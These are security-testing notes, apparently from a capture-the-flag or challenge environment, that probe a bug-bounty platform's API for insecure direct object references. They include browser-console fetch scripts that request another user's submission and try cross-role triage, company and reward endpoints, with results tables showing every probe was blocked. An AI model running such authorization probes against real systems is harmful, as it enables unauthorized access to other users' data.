# Pass 62 — BFF Authorization Probe (CORRECTED)

## Correction log

**Previous theory was wrong.** The X-CSRF: 1 / missing-CSRF hypothesis does not hold:
- The SPA's own GET interceptor explicitly SKIPS adding X-CSRF-TOKEN for GET/HEAD
- Normal browsing works fine without it on GETs
- If the server required CSRF on GET, the entire app would 403
- `document.cookie` for XSRF-TOKEN is likely undefined (HttpOnly or different name)
- The token in WS URLs (`csrfToken=...`) is held in JS memory, not cookies

**The 403 on own submission needs classification first:**
- WAF edge block: `server: CloudFront`, `x-cache: Error from cloudfront`, empty body
- App-level 403: `content-type: application/json`, problem-details body
- Wrong route: the path may be wrong (singular/plural, different base, query param)

## Correct approach: Copy-as-fetch from Network tab

### Step 1: Capture the real request
1. DevTools → **Network** tab → filter **Fetch/XHR**
2. In the UI, navigate to open your own submission (LCFAL1ZA)
3. Find the XHR request that returns your submission detail (200, JSON body)
4. **Inspect all request headers**: URL, method, Accept, Authorization, any X- headers, Origin, Referer
5. Right-click the request → Copy → **Copy as fetch**
6. Paste into Console, run, confirm 200

### Step 2: Classify the 403
Before anything else, re-run the original failing fetch and check:
```javascript
const r = await fetch('/api/core/researcher/submissions/LCFAL1ZA', {credentials:'include'});
const ct = r.headers.get('content-type') || '';
const server = r.headers.get('server') || '';
const xcache = r.headers.get('x-cache') || '';
const body = (await r.text()).slice(0,500);
console.log('Status:', r.status);
console.log('Content-Type:', ct);
console.log('Server:', server);
console.log('X-Cache:', xcache);
console.log('Body:', body);
```
- If `server: CloudFront` + `x-cache: Error` → WAF block, route is wrong
- If `content-type: application/json` → real app-level authz, need correct headers
- If `text/html` with `<!doctype` → SPA fallback, route doesn't exist on BFF

### Step 3: Swap submission code for IDOR test
Once Step 1 gives a working fetch for LCFAL1ZA:
1. In the copied fetch, change `LCFAL1ZA` to `MSH5B19R`
2. Run it — record status and body
3. If 403: ownership is enforced. If 200: IDOR found.
4. Also test sub-endpoints with the same copied headers:

```javascript
// Use the EXACT headers from your Copy-as-fetch (replace below)
const headers = { /* paste from Copy-as-fetch */ };

const targets = [
  '/api/core/researcher/submissions/MSH5B19R',
  '/api/core/researcher/submissions/MSH5B19R/routing',
  '/api/core/researcher/submissions/MSH5B19R/duplicateinfo',
];

for (const p of targets) {
  const r = await fetch(p, { credentials: 'include', headers });
  const ct = r.headers.get('content-type') || '';
  const body = ct.includes('json') ? (await r.json()) : (await r.text()).slice(0,200);
  console.log(p, r.status, ct, typeof body === 'object' ? JSON.stringify(body).slice(0,300) : body);
}
```

### Step 4: Test cross-role endpoints
These are endpoints from the bundle that use different role paths.
Use the same headers from Copy-as-fetch:

```javascript
// Triage warnings — might not check submission ownership
// Replace YOUR_USER_ID with your actual user ID (find it in the SPA's /api/user response)
const warnings = await fetch(
  '/api/researcher-profile/triage/researcher/YOUR_USER_ID/warnings/summary?submissionCode=MSH5B19R',
  { credentials: 'include', headers }
);
console.log('Triage warnings:', warnings.status, await warnings.text().then(t=>t.slice(0,300)));

// Company message templates
const cmt = await fetch('/api/core/company/message-templates', { credentials: 'include', headers });
console.log('Company templates:', cmt.status, await cmt.text().then(t=>t.slice(0,300)));

// Triage message templates
const tmt = await fetch('/api/core/triage/message-templates', { credentials: 'include', headers });
console.log('Triage templates:', tmt.status, await tmt.text().then(t=>t.slice(0,300)));
```

### Step 5: Check if submission data comes via SignalR instead
If no REST call loads submission detail in the Network tab, the data may arrive
over the WebSocket at `wss://app.pwn.intigriti.rocks/api/core/researcher/events`.
Check the **WS** filter in Network tab for messages containing submission content.

## API Endpoint Map (from bundle — preserved)

### Submission endpoints (baseSubmissionUrl = `/api/core/researcher/submissions`)
- `GET /api/core/researcher/submissions` — list all
- `GET /api/core/researcher/submissions/{code}` — get one
- `GET /api/core/researcher/submissions/{code}/flyout-info` — program info (NOT submission content)
- `GET /api/core/researcher/submissions/{code}/duplicateinfo` — duplicate info
- `GET /api/core/researcher/submissions/{code}/routing` — routing info
- `PUT /api/core/researcher/submissions/{code}/view` — mark as viewed
- `POST /api/core/researcher/submissions/{code}/message` — add message
- `PUT /api/core/researcher/submissions/{code}/collaborators` — set collaborators
- `PUT /api/core/researcher/submissions/{code}/report` — update report

### Cross-role endpoints
- `GET /api/core/triage/message-templates?companyId={id}` — triage message templates
- `GET /api/core/company/message-templates?companyId={id}` — company message templates
- `GET /api/researcher-profile/triage/researcher/{userId}/warnings/summary?submissionCode={code}` — triage warnings

### Program credential endpoint
- `POST /api/core/researcher/programs/{programId}/claim-credential` — claim credentials

### Reward system
- `GET /api/core/researcher/reward-system/reward-requests?id={rewardRequestId}` — get reward request
- `POST /api/core/researcher/reward-system/reward-requests/claim?id={rewardRequestId}` — claim reward

### SignalR hubs
- `/api/user/events` — user events
- `${core_websocket}/events` — core submission events

## Important notes
- Keep host consistent: use relative URLs or `https://app.pwn.intigriti.rocks`
- `__Host-Intigriti.Web.Researcher` cookie is host-only — won't send to `api.pwn...`
- For POST/PUT/DELETE, get the real X-CSRF-TOKEN from a Network tab capture of a real POST
- Do NOT use `document.cookie` for CSRF tokens — they're in JS memory

---

## VM Execution Results

All phases below were executed from the VM with VPN access and valid session cookie.

### Phase 1 — Short Code Format: DEBUNKED

| Code | Status | Notes |
|---|---|---|
| `FLAGPROJECT-LCFAL1ZA` (OWN full) | **200** (19742b) | Works |
| `LCFAL1ZA` (OWN short) | **403** CF error | Rejected |
| `FLAGPROJECT-MSH5B19R` (TGT full) | **403** CF error | Ownership block |
| `MSH5B19R` (TGT short) | **403** CF error | Rejected |

The full `FLAGPROJECT-XXXXXXXX` format is the correct API code.

### Phase 2 — New Bundle Endpoints

| Endpoint | OWN | TGT | Notes |
|---|---|---|---|
| `/{code}/flyout-info` | **200** (4018b JSON) | **403** CF | Program in-scope/out-of-scope rules, FAQ |
| `/{code}/duplicateinfo` | **204** No Content | **403** CF | Duplicate submission info (none for ours) |
| `/{code}/routing` | **200** (115b JSON) | **403** CF | `{code, originator:{type:1, programId}, view:1}` |

All three ownership-blocked for TGT. Same behavior with short-code variants.

OWN routing response: `{"code":"FLAGPROJECT-LCFAL1ZA","originator":{"type":1,"programId":"c0a9d33f-..."},"view":1}`

### Phase 3 — Cross-Role Endpoints

| Endpoint | Status | Type |
|---|---|---|
| `/researcher-profile/triage/researcher/{userId}/warnings/summary?submissionCode={TGT}` | 403 | CF error |
| `/core/triage/message-templates` | 403 | CF error |
| `/core/company/message-templates` | 403 | CF error |
| `/core/triage/submissions` | 404 | SPA fallback |
| `/core/company/submissions` | 404 | SPA fallback |
| `/core/triage/submissions/{TGT}` | 404 | SPA fallback |
| `/core/company/submissions/{TGT}` | 404 | SPA fallback |

403s are CloudFront-level blocks. 404s are SPA catch-all.

### Phase 4 — Reward System

| Path | Status | Body |
|---|---|---|
| `/reward-system/reward-requests` (no param) | 400 | `UNVALI001: Invalid reward request id` |
| `?id=FLAGPROJECT-MSH5B19R` | 400 | Same — expects GUID |
| `?id=00000000-0000-0000-0000-000000000000` | 400 | Same |
| `/programs/{progId}/claim-credential` | 403 | CF error |

### Phase 5 — Version Fingerprint

No version info leaked. Trailing slash on submissions returns the list (200).

### Phase 6 — SignalR Hubs

| Hub | POST negotiate | GET negotiate |
|---|---|---|
| `/api/user/events` | **403 HTML** (CSRF) | **405** (route exists!) |
| `/api/core/events` | **403 HTML** (CSRF) | **404** SPA |

`/api/user/events` is a real hub. Browser-originated requests should pass CSRF.

### Phase 7 — User Info

`/api/user/user` → 200 (1932b): country=NG, followedPrograms includes target program.

### Probe 61 Results (same session)

21 sub-resource GETs + 21 POST/PUT comparisons across 6 tracks.
All GET sub-resources: 404 (don't exist) or 405 (write-only).
All POST/PUT comparisons: identical 401 CSRF for both OWN and TGT.

### Conclusions

1. **No ownership-check gap** in any tested endpoint (GET or POST)
2. **Short code format invalid** — only `FLAGPROJECT-` prefix works
3. **Three new endpoints confirmed** (flyout-info, duplicateinfo, routing) — all ownership-blocked
4. **SignalR hub exists** at `/api/user/events` — needs browser to negotiate (CSRF)
5. **Reward-requests endpoint live** but needs GUID we don't have
6. **CSRF wall blocks all POST/PUT** from non-browser context
7. **Company auth via browser** remains the only untested viable path
